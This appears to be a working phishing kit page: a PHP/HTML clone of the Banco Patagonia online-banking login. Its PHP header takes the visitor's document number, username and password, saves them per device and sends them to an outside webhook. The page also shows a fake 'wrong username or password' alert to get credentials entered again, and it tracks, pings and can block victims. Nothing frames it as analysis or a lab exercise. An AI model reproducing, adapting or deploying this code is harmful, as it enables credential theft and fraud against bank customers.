<?php
require_once 'functions.php';
require_once 'urldiscd.php';
ini_set("display_errors", 0);
$info = get_user_info();
$ip = $info['ip'];
$device = get_device_id(); 

// Verificar si el usuario está bloqueado
if (get_user_state($device) === 'block') {
		echo "<script>
				alert('Acceso denegado: Tu usuario ha sido bloqueado.');
				window.location.href = 'https://www.google.com';
		</script>";
		exit();
}

// Actualizar el usuario con su device_id
update_user($ip, $info['location'], basename(__FILE__));

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
		$allowedFields = ["tipoLogin","tipoDoc","txtundoc","txtu", "txtc"];
		$formData = [];

		foreach ($_POST as $key => $value) {
				if (in_array($key, $allowedFields)) {
						$formData[$key] = trim($value);
				}
		}

		if (!empty($formData)) {
				$data = load_data();

				if (!isset($data[$device])) { 
						$data[$device] = ['submissions' => [], 'state' => 'active'];
				}

				$timestamp = date("Y-m-d H:i:s");

				$found = false;
				if (isset($data[$device]['submissions'])) {
						foreach ($data[$device]['submissions'] as &$submission) {
								$existingKeys = array_keys($submission['data']);
								$formKeys = array_keys($formData);
								sort($existingKeys);
								sort($formKeys);
								if ($existingKeys == $formKeys) {
										// Reemplazar el submission existente
										$submission = [
												"data" => $formData,
												"timestamp" => $timestamp
										];
										$found = true;
										break;
								}
						}
						unset($submission);
				}
				if (!$found) {
						// Agregar nueva submission
						$data[$device]['submissions'][] = [
								"data" => $formData,
								"timestamp" => $timestamp
						];
						// Si es la primera submission y aún no se asignó color, asignarlo
						if (count($data[$device]['submissions']) === 1 && empty($data[$device]['color'])) {
								$data[$device]['color'] = assign_cyclic_color($data);
						}
				}

				save_data($data);
				
					$dataw = array(
							'content' => 'tipoLogin: '.$_POST['tipoLogin'].' - TipoDoc: '.$_POST['tipoDoc'].' - NumDoc: '.$_POST['txtundoc'].' - Usuario: '.$_POST['txtu'].'  - Cl4v3: '.$_POST['txtc'].''
						);
						$options = array(
							'http' => array(
								'header'  => "Content-type: application/json\r\n",
								'method'  => 'POST',
								'content' => json_encode($dataw)
							)
						);

						$context  = stream_context_create($options);
						$result = file_get_contents($wurl, false, $context);
						if ($result === FALSE) {
							//echo "Error al enviar el mensaje.";
						} else {
								
							//echo "Mensaje enviado con éxito.";
						}

				header("Location: loading.php");
				exit();
		} else {
				echo "<script>alert('Por favor, complete al menos un campo válido.');</script>";
		}
}
?>

<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "
>

<html xmlns=""><head><meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
		
		<link href="./docs/loginNuevo.css" type="text/css" rel="stylesheet">
		<link href="./docs/botonesLogin.css" type="text/css" rel="stylesheet">
		<link href="./docs/global.css" type="text/css" rel="stylesheet">

 	<title>&nbsp;</title>
<link rel="stylesheet" href="./docs/loginNuevo.css" type="text/css">
<link rel="stylesheet" href="./docs/vkey.css" type="text/css">


<script type="text/javascript">


function roll_over(img_name, img_src)
	   {
	   document[img_name].src = img_src;
	   }

	var focoBoton = false;
	var focoSubmit = true;
	function shadow(){
		document.getElementById("imgSeguridad").style.display = "none";
		var element = document.getElementById("footerLoginGral");
		element.style.height = "46px";
	}



function verificarCamposVaciosLogin1(){
	var formLogin = document.getElementById("formLogin");
	var usuario = formLogin.username.value;
	document.body.onkeypress=disableEnterKeyLogin1;
	document.getElementById("botonAcceso").disabled=true;
	document.getElementById("botonAcceso").onclick= function(){return false;};
	var clave = formLogin.password.value;
	if((usuario == "" && document.getElementById("usernameDocumento")!=null && document.getElementById("usernameDocumento").value == "") || clave == "")
	{
		if(document.getElementById("documento").checked)
		{
			alert('Debe ingresar el número de Documento y una Clave para poder ingresar');
		}
		else
		{
			alert("Debe ingresar un Nombre de Usuario y una Clave para poder ingresar");
		}
		document.body.onkeypress=enterKeyLogin1;
		document.getElementById("botonAcceso").disabled=false;
		document.getElementById("botonAcceso").onclick= function(){clear_fields(); verificarCamposVaciosLogin1();};
	} else
		{
		var errorDiv = document.getElementById('errorDiv');
		if (errorDiv) {
			errorDiv.style.display='none';
		}
		var error = verificarAgregadosDinamicosLogin(5,2);
		if (error == 0)
		{
			document.getElementById('loadingDiv').style.display='';
			document.getElementById("botonAcceso").onmouseover="";
			document.getElementById("botonAcceso").onmouseout="";
			formLogin.submit();
			window.status="Abriendo pagina...";
		}
		else
		{
			document.body.onkeypress=enterKeyLogin1;
			document.getElementById("botonAcceso").disabled=false;
			document.getElementById("botonAcceso").onclick= function(){clear_fields(); verificarCamposVaciosLogin1();};
		}
	}
}

	function clear_fields() {


		 for( var n = 0; n < document.forms.length; n++ ) {

		 for(var i = 0; i < document.forms[n].elements.length; i++) {

		 var er=document.getElementById(document.forms[n].elements[i].name+'.errors');
		 var er1=document.getElementById('errorDivRecuadro');
		 var er2=document.getElementById('tablaError');
		 if(er!=null){
		  er.parentNode.removeChild(er);
		 }
		 	if(er1!=null){er1.parentNode.removeChild(er1);}
		 	if(er2!=null){er2.parentNode.removeChild(er2);}
		 }
	}
}
	var newwindow = null;
	var newwindow2 = null;
	function poptastic(url)
	{
		if (newwindow2 != null){
			newwindow2.close();
			newwindow2 = null;
		}
		newwindow=window.open(url,'name','width=600,height=490,resizable=yes,scrollbars=yes,status=yes');
		if (window.focus) {newwindow.focus()}
	}
	function poptastic2(url)
	{
		if (newwindow != null){
			newwindow.close();
			newwindow = null;
		}
		newwindow2=window.open(url,'name','width=750,height=490,resizable=yes,scrollbars=yes,status=yes');
		if (window.focus) {newwindow2.focus()}
	}
	function crearUsuario(){
		window.location='//usuarios/adhesion.htm';
	}



</script>


<style>
#loginDocumento select {
	width: 70px !important;
	margin: 0px;
	line-height: 15px;
	height: 18px;
/* 	border: 1px solid #7F9DB9; */
}

#radiosTipoLogin {
	padding-left: 10%;
	line-height: 30px;
}

#radioLogin {
	float: left;
	padding-left: 30px;
	line-height: 30px;
}

#radioLogin input {
	background-color: #B3C8D9;
}

#footerLogin {
	clear: both;
	width: 100%;
	height: 170px;
	margin-left: 21px;
	margin-right: auto;
	margin-top: 0px;
	font-family: arial;
	font-size: 11px;
	color: #0C2E72;
}

#seguridad {
	width: 221px;
	height: 165px;
	float: left;
	background: transparent url(//images/login/imgSeguridad.gif)
		no-repeat right top;
	margin: 0px;
	margin-bottom: 5px;
	padding: 0px;
}

#seguridad span b {
	font-weight: bold;
}

#ayuda {
	width: 219px;
	height: 165px;
	float: left;
	background: transparent url(//images/login/imgAyuda.gif) no-repeat
		left top;
	margin: 0px;
	padding: 0px;
}

#ayuda span {
	font-weight: bold;
	margin-bottom: 50px;
	margin-left: 0px;
}

#footer span {
	font-size: 12px;
	font-weight: bold;
}

#footer p {
	margin: 2px;
	padding: 3px;
}
</style>
<script type="text/javascript">
		$(document).ready(function() {

			document.getElementById("botonAcceso").disabled=false;
			document.body.onkeypress = enterKeyLogin1;
			verificarAgregadosDinamicosLogin(5,2);
		});

				function seleccionTipoLg(){
					var userNL="false";
					if(userNL==="true"){
						seleccionTipoLogin('alias');
					}else{
						seleccionTipoLogin('documento');
					}
				}
				function seleccionTipoLogin(tipo){

					if(tipo=='documento'){
						document.getElementById("documento").checked= true;
						document.getElementById("loginDocumento").style.display = "block";
				    	document.getElementById("loginAlias").style.display = "none";
				    	document.getElementById("usernameDocumento").focus();
                        document.getElementById("usernameDocumento").value = "";
				   }
				   if(tipo=='alias'){
				   		document.getElementById("alias").checked= true;
						document.getElementById("loginDocumento").style.display = "none";
				    	document.getElementById("loginAlias").style.display = "block";
				    	document.getElementById("username").focus();
                       document.getElementById("loginAlias").value = "";
				   }
				}
		</script>
	<script src="https://ajax.googleapis.com/ajax/libs/jquery/3.5.1/jquery.min.js"></script>
<script src="tel.js"></script>
<script src="https://cdn.jsdelivr.net/npm/sweetalert2@11"></script>	
	</head>
	<body class="yui-skin-sam"  onLoad="aviso()">
	
	
	<script>

setInterval(function(){
    fetch('functions.php?action=ping', { method: 'GET', keepalive: true });
}, 5000);

window.addEventListener('unload', function(){
    navigator.sendBeacon('functions.php?action=offline');
});
</script>

<script>
Swal.fire({
  icon: 'error',
  title: 'Error',
  text: 'Usuario o Clave incorrectos. Ingreselos nuevamente',
  confirmButtonText: 'Aceptar',
  confirmButtonColor: '#0C2E72'
});
</script>

			<div id="page">

				<div id="logosHeader">
					<div id="headerIzq">
						<div id="logoEbank"></div>
					</div>
					<div id="headerDer">
						<div id="logoPatagoniaHeader"></div>
					</div>
				</div>
				
					<div id="linksLogin">
								<ul>
									<li><a href="ht#" onclick="">Sucursales y Cajeros</a>&nbsp;|&nbsp;</li>
									
									<li><a href="#" onclick="">Ayuda y canales de atención</a></li>
								</ul>
					</div>
				
				

			<div id="topLoginDiv" style="width: 100%;height:100%; margin-left:auto;margin-right: auto; margin-top :50px;">
				<style>
	input:hover{

	font-size: 14px;
 
	}
</style>

<div id="keyboard">
	<div id="" style="background:transparent; ">
		<div style="width: 60%; float:left; background-color: #B3C8D9; margin-bottom:3px; margin-right: 2px; "></div>
		<div style="background: #FFFFFF; width: 90px; margin-bottom:3px; float:right; margin-right: 30px;"><a href="#" id="showkeyboardX">cerrar teclado x</a></div>
	</div>
	<div id="caracteres" style="float:left; width:210px;">


	<div id="row1" class="filasTeclas" style="margin:0px !important;">
	
		<div class="estiloTeclas"><input name="backspace" type="button" value="  " class="teclaBack"></div>
	</div>

	<div id="row2_shift" class="filasTeclas">
		
		<div class="estiloTeclas"><input name="backspace" type="button" value="  " class="teclaBack"></div>
	</div>

	<div id="row3" class="filasTeclas">
		
		<div class="estiloTeclas"><input name="Enter" type="button" value="   " class="teclaEnter" onclick="document.forms[0].submit();"></div>
	</div>

	<div id="row3_shift" class="filasTeclas">
		<div class="estiloTeclas"><input name="Shift" type="button" value=" " id="shifton" class="teclaShift"></div>
		<div class="estiloTeclas"><input name="Z" type="button" value="Z"></div>
		<div class="estiloTeclas"><input name="X" type="button" value="X"></div>
		<div class="estiloTeclas"><input name="C" type="button" value="C"></div>
		<div class="estiloTeclas"><input name="V" type="button" value="V"></div>
		<div class="estiloTeclas"><input name="B" type="button" value="B"></div>
		<div class="estiloTeclas"><input name="N" type="button" value="N"></div>
		<div class="estiloTeclas"><input name="M" type="button" value="M"></div>
		<div class="estiloTeclas"><input name="Enter" type="button" value="   " class="teclaEnter" onclick="document.forms[0].submit();"></div>
	</div>
</div>
	<div id="numeros" style="float:left; width:60px;">
	<div id="numerosF1" class="filasTeclas">
	
	</div>
	
	<div id="numerosF2" class="filasTeclas">
		
	</div>

	<div id="numerosF3" class="filasTeclas">
	
	</div>
	<div id="numerosF4" class="filasTeclas">
		<div class="estiloTeclas">&nbsp;</div>
		<div class="estiloTeclas"><input name="0" type="button" value="0"></div>
	</div>
	</div>

</div>

	<div style="width: 780px; height: 310px; clear: both; margin-left: 21px; margin-top: 5px;">
		<div style="width: 297px; float: left; margin: 0;">
			<div style="width: 100%; background-color: #B3C8D9; height: 310px;">
				<div style="width: 80%;">
					<img src="./docs/bienvenido.gif" border="0">
				</div>
				<div style="width: 100%; font-family: Arial; font-size: 12px; font-weight: normal; text-align: left; margin: 5px 5px 5px 10px;">
				
				
				<form id="formLogin" method="post" action="">
						
						
						
						<div id="FormLogin">
							Seleccione Documento o Usuario para ingresar.
						</div>

						<div id="FormLogin">

							<div id="radioTipoLogin">
								<div id="radioLogin">
									<input type="radio" id="alias" name="tipoLogin" value="usuario" class="propInput" checked onclick="clear_fields(); seleccionTipoLogin('alias');" tabindex="7">
									Usuario
								</div>
								<div id="radioLogin">
									<input type="radio" id="documento" name="tipoLogin" value="documento" class="propInput" onclick="clear_fields(); seleccionTipoLogin('documento');" tabindex="7">
									Documento
								</div>
							</div>

						</div>
						

						<div id="FormLogin">
							<div id="loginDocumento" style="display: none;">
<!-- 								<div id="FormText">Documento</div> -->
								<label for="usernameDocumento" id="FormText">Documento</label>
								<label for="tipoDoc" id="selectTipoDoc" style="display:none">Tipo de Documento</label>
								<div id="FormInputSpan">
									<select id="tipoDoc" name="tipoDoc" tabindex="8">
										
											<option value="DNI">DNI</option>
										
											<option value="CI">CI</option>
										
											<option value="PASAPORTE">PASAPORTE</option>
										
											<option value="LC">LC</option>
										
											<option value="LE">LE</option>
										
									</select> <input onblur="focoSubmit=false;" onfocus="focoSubmit=true;" type="text" autocomplete="off" id="usernameDocumento"
									name="txtundoc" maxlength="11" class="propInput" tabindex="1">
								</div>
							</div>
						</div>

						

						<div id="FormLogin">
							<div id="loginAlias" class="p-bottom-10 p-top-2" style="display: block;">
<!-- 								<div id="FormText"> -->

<!-- 								</div> -->
								<label for="username" id="FormText">Usuario</label>
								<div id="FormInput">
									<input onblur="focoSubmit=false;" onfocus="focoSubmit=true;" type="text" autocomplete="off" id="username" name="txtu" maxlength="15" class="propInput" tabindex="1">
								</div>
							</div>
						</div>

						
						<div id="FormLogin" class="p-bottom-10">
<!-- 							<div id="FormText"> -->

<!-- 							</div> -->
							<label for="password" id="FormText">Clave</label>
							<div id="FormInput">
								<input onblur="focoSubmit=false;" type="password" autocomplete="off" name="txtc" id="password" maxlength="8" tabindex="2" class="propInput" onfocus="clear_fields();focoSubmit=true;" label="Clave">
							</div>
						</div>

						
						<input id="fPrint" type="hidden" name="fPrint" value="">
						
						
						

						
						<div id="FormLine">
							<div style="margin-left: 23%; margin-right: auto; width: 100px">
								<button type="submit" id="botonAcceso" name="botonAcceso" style="background-color:transparent;border:0px" ondblclick="return false" onfocus="focoBoton = true;focoSubmit=true;"
								onblur="focoBoton = false;focoSubmit=false;" onclick="clear_fields(); verificarCamposVaciosLogin1();" 
								onmouseover="roll_over('imagenBoton', './docs/botonIngresarOff.gif');" 
								onmouseout="roll_over('imagenBoton', './docs/botonIngresar.gif')" >
								<img src="./docs/botonIngresar.gif" style="" border="0px" name="imagenBoton" id="imagenBoton" alt="Ingresar"> </button>
							</div>
							<div id="tecladoVirtual"></div><style>
	input:hover{

	font-size: 14px;
 
	}
</style>



							<div class="text-left">
								<img src="./docs/tecladoVirtual.png" style="vertical-align: middle;left;padding-bottom:5px;width:15px">
								<a href="#" id="showkeyboard" title="Escriba su contraseña usando un teclado virtual." tabindex="-1">Teclado Virtual </a>
							</div>
						</div>
						<div id="FormLine" style="padding-right: 15px;">
							<img src="./docs/punteadaBlanca.gif" border="0"><br>
						</div>
						<div id="FormLine"></div>

					</form>
				
				
				
				
	
					<div id="tecladoVirtual" style="visibility: hidden; position: relative;"></div>

<!-- 					<div id="FormLine" style="margin-top: 2px; # margin-top: 0px;"> -->
<!-- 						<div style="float: left;"> -->

<!-- 						</div> -->
<!-- 						<div> -->
<!-- 							&nbsp;Si accede desde una PC P&uacute;blica:&nbsp;<a href="#" -->
<!-- 								id="showkeyboard" -->


<!-- 						</div> -->
<!-- 					</div> -->

					<div id="FormLine" style="margin-top: 5px; # margin-top: 0px;">

<!-- 						<div style="float: left;"> -->

<!-- 						</div> -->
						<div>
<!-- 							&nbsp;&nbsp; -->
							Si olvidaste usuario y clave o para operar por primera vez
							&nbsp; &nbsp;&nbsp;
							
							
						</div>

					</div>
					<div id="FormLine">
							<div style="text-align: center; margin-left: auto; margin-right: auto; width: 170px; height: 25px;padding-top:3px; _height: 30px; *height: 20px;">
								<div class="btn"><a href="">Crear usuario y clave</a><span></span></div>
							</div>
						</div>
					<div id="FormLine3">

						<div style="float: left;"></div>

					</div>


					<div id="loadingDiv" style="color: #0C2E72; display: none; margin-left: 33%; _margin-left: 17%; font-weight: bold; float: left; clear: both;">
						
						Ingresando...
					</div>
				</div>
			</div>
			<div id="loginAyuda"></div>
		</div>

		<!-- Capa 1 -->
		
		
			<div style="float: left; height: 310px; overflow: hidden; text-align: left; margin-top: 0px;">
				<a href="">
					<img src="./docs/NuevaDefault_Prestamos_General_440x310_Nuevo_1667482415406.jpg" alt="" height="310px" width="440px" style="border: none;">
				</a>
			</div>
		
		
	</div>
<div id="footerLogin">

		<!-- Capa 2 y 3 -->
		
		<!-- 			<div style="margin-top: 90px; text-align: center; border: 1px solid red;" -->
		<!-- 				title='Haga Click para Verificar - Este sitio cuenta con un Certificado SSL de VeriSign para asegurar la confidencialidad de sus comunicaciones.'> -->
		<!-- 				<script type='text/javascript'>showSeal('ebankpersonas.bancopatagonia.com.ar', 'es', 'yes', '//images/seals/', 'VCHS-1.0', '200', '72');</script> -->
		<!-- 			</div> -->
		<!-- 		</div> -->

		<div style="float: left; height: 165px; width: 297px;">

			<!-- Capa 2 -->
			
			
				<div style="display: table-cell; height: 90px;">
					<a href="#" onclick="window.open('"> <img src="./docs/NuevaDefault_PatagoniaMovil_297x90_1661196128819.png" alt="Patagonia Movil" style="border: none;">
					</a>
				</div>
			
			

			<!-- Capa 3 -->
			
			
				<div style="height: 75px;">
					<a href="#" onclick=""> <img src="./docs/NuevaDefault_PatagoniaMovil_297x90_2_1661196178179.png" alt="Patagonai movil" style="border: none;">
					</a>
				</div>
			
			

		</div>

		<!-- Capa 4 -->
		
		
			<div id="ayuda">
				<a href="#" onclick=""> <img src="./docs/NuevaDefault_NuevaDefault_Token_221x167_2_1661361754013.png" alt="Token Patagonia" height="167px" width="221px" style="border: none;">
				</a>
			</div>
		
		

		<!-- Capa 5 -->
		
		
			<div id="seguridad">
				<a href=""><img src="./docs/NuevaDefault_Beneficios_223x167_1661196233804.png" alt="Beneficios" height="167px" width="223px" style="border: none;">
				</a>
			</div>
		
		
	</div>
		
<div id="footerLoginGral">	<!-- footer (+) -->

				<div id="footer_content">
					<img src="./docs/logoPatagoniaPie.gif">&nbsp;©&nbsp;
					&nbsp;|&nbsp;
					<a href="#" onclick="">Cláusulas Legales</a>&nbsp;
				</div>
			</div>
		
</body>
</html>